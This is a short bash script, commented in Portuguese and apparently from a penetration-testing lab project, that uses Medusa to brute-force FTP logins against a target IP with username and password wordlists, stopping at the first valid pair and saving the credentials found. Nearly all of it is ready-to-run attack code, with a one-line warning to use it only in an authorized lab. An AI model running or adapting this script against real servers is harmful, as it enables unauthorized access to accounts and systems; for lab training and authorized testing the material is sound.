#!/usr/bin/env bash
#
# 02_bruteforce_ftp.sh — Forca bruta em FTP com Medusa
# Uso: ./02_bruteforce_ftp.sh <IP_DO_ALVO>
#
# AVISO: Use apenas em ambiente de laboratorio autorizado.

set -euo pipefail

ALVO="${1:-192.168.56.102}"
USUARIOS="../wordlists/usuarios.txt"
SENHAS="../wordlists/senhas.txt"
SAIDA="../images/resultado_ftp.txt"

echo "[*] Iniciando forca bruta FTP contra ${ALVO}..."

medusa -h "${ALVO}" \
       -U "${USUARIOS}" \
       -P "${SENHAS}" \
       -M ftp \
       -t 4 \
       -f \
       -O "${SAIDA}"

echo "[+] Concluido. Verifique as credenciais validas em ${SAIDA}"
